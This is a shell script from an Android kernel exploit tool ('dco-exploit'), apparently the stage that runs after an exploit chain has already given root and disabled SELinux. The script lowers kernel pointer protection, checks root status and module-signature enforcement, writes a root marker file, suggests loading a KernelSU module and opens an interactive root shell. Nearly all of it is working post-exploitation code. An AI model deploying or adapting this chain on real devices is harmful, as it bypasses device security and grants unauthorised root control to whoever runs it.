#!/system/bin/sh
# Entered via LIO_KR_SHELL after the single-run 43499 chain lands uid=0 + caps.
# The chain already set selinux enforcing=0; sig_enforce stays on unless
# --disable-sig-enforcing was given alongside --root-shell.
echo 0 > /proc/sys/kernel/kptr_restrict 2>/dev/null
echo "=== dco-exploit --root-shell ==="
id
cat /proc/self/status | grep -E "^Uid|^Gid|^CapPrm|^CapEff|^CapBnd"
echo -n "enforce="; cat /sys/fs/selinux/enforce
echo -n "sig_enforce="; cat /sys/module/module/parameters/sig_enforce
echo "ROOT_SHELL_OK uid=$(id -u)" > "${DCO_ROOT_MARKER:-/data/local/tmp/.dco_root_shell_ok}"
if [ "$(cat /sys/module/module/parameters/sig_enforce 2>/dev/null)" = "N" ]; then
  echo "tip: KSU: ./libksud.so insmod ./kernelsu_shim_v3.ko  (kptr_restrict=0, sig_enforce=0)"
else
  echo "tip: sig_enforce is still Y; insmod needs --root-shell --disable-sig-enforcing"
fi
if [ -t 0 ]; then
  # loader stdout/stderr are piped to tee, so fd 1/2 are not a tty here and
  # mksh would not print a prompt.  Reattach the interactive shell to the
  # controlling tty (prompt + line editing + job control) when available.
  if ( : </dev/tty >/dev/tty 2>&1 ) 2>/dev/null; then
    exec /system/bin/sh -i </dev/tty >/dev/tty 2>&1
  fi
  exec /system/bin/sh -i
else
  # no tty (e.g. adb shell "cmd", piped input): plain sh avoids mksh's
  # "can't find tty fd" / "won't have full job control" warnings.
  exec /system/bin/sh
fi
